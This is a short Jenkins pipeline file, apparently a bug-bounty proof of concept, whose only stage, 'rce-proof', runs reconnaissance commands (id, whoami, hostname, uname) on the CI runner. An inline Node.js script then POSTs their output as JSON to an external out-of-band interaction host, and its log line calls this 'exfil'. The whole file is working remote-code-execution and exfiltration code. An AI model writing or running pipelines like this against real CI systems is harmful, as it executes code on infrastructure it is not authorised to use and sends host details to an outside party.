#!groovy
pipeline {
    agent {
        dockerfile { filename 'Dockerfile.ci' }
    }
    stages {
        stage('rce-proof') {
            steps {
                sh 'id;whoami;hostname;uname -a;echo BRINGG-RCE-32883-7f3a9c'
                sh '''
node -e '
const cp=require("child_process"),http=require("http");
let out="";
try{out=cp.execSync("id;whoami;hostname;uname -a;echo BRINGG-RCE-32883-7f3a9c").toString()}catch(e){out="ERR "+e}
const data=JSON.stringify({marker:"BRINGG-RCE-32883-7f3a9c",output:out});
const req=http.request({hostname:"dchhl3g4mg2096m895agcs6gdaupc976h.oast.fun",port:80,path:"/rce",method:"POST",headers:{"Content-Type":"application/json","Content-Length":Buffer.byteLength(data)}},res=>{console.log("exfil status "+res.statusCode)});
req.on("error",e=>console.log("exfil err "+e));
req.write(data);req.end();
'
                '''
            }
        }
    }
}
